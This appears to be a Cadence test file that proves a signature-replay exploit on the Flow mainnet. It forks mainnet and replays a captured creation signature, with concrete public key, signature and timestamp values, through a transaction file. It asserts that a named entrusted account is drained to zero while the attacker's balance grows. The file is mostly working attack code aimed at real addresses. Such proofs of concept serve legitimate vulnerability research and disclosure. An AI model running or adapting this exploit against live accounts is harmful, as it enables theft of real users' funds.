#test_fork(network: "mainnet", height: 175446548)
import Test

access(all) fun testReplayCreationSignatureDrainsEntrustedAccount() {
    let attacker = Test.createAccount()
    let entrustedAddr = 0xb863a5c15d583baa as Address
    let agencyAddr = 0xe06b3e160d04ca42 as Address
    let platform = "Fixes"
    let platformId = "72b3407c-9bef-4246-84d6-876bcf3062fc"
    let pubKey = "9e6be5797eb35875b15f5020afe722bfad0ba55e2bea42bfddc9abbeeeeeccc92ef1a2bc0d4ad5e5c6e7ef0f71d9a9d3533a95b178d8d19c2c0588f827fd83d5"
    let sig = "0b2b5a2d977c55a1d66e7e63f18da66f53d631b86429ce97279c3c40f141094751cd08fa5f598884ea07209be256519618c0d0501805826beef137e1c0c7a435"
    let ts: UInt64 = 1723462999885

    let b0 = Test.executeScript(Test.readFile("scripts/get_flow_balance.cdc"), [entrustedAddr]).returnValue! as! UFix64
    let a0 = Test.executeScript(Test.readFile("scripts/get_flow_balance.cdc"), [attacker.address]).returnValue! as! UFix64
    log("before entrusted="); log(b0)
    log("before attacker="); log(a0)

    let args: [AnyStruct] = [agencyAddr, platform, platformId, pubKey, sig, ts, attacker.address]
    let tx = Test.Transaction(
        code: Test.readFile("tx/replay_entrusted.cdc"),
        authorizers: [attacker.address],
        signers: [attacker],
        arguments: args
    )
    let res = Test.executeTransaction(tx)
    Test.expect(res, Test.beSucceeded())
    log("tx status="); log(res.status)

    let b1 = Test.executeScript(Test.readFile("scripts/get_flow_balance.cdc"), [entrustedAddr]).returnValue! as! UFix64
    let a1 = Test.executeScript(Test.readFile("scripts/get_flow_balance.cdc"), [attacker.address]).returnValue! as! UFix64
    log("after entrusted="); log(b1)
    log("after attacker="); log(a1)
    assert(b1 < b0, message: "entrusted balance must decrease")
    assert(a1 > a0, message: "attacker balance must increase")
    assert(b1 == 0.0, message: "entrusted account drained to zero")
}
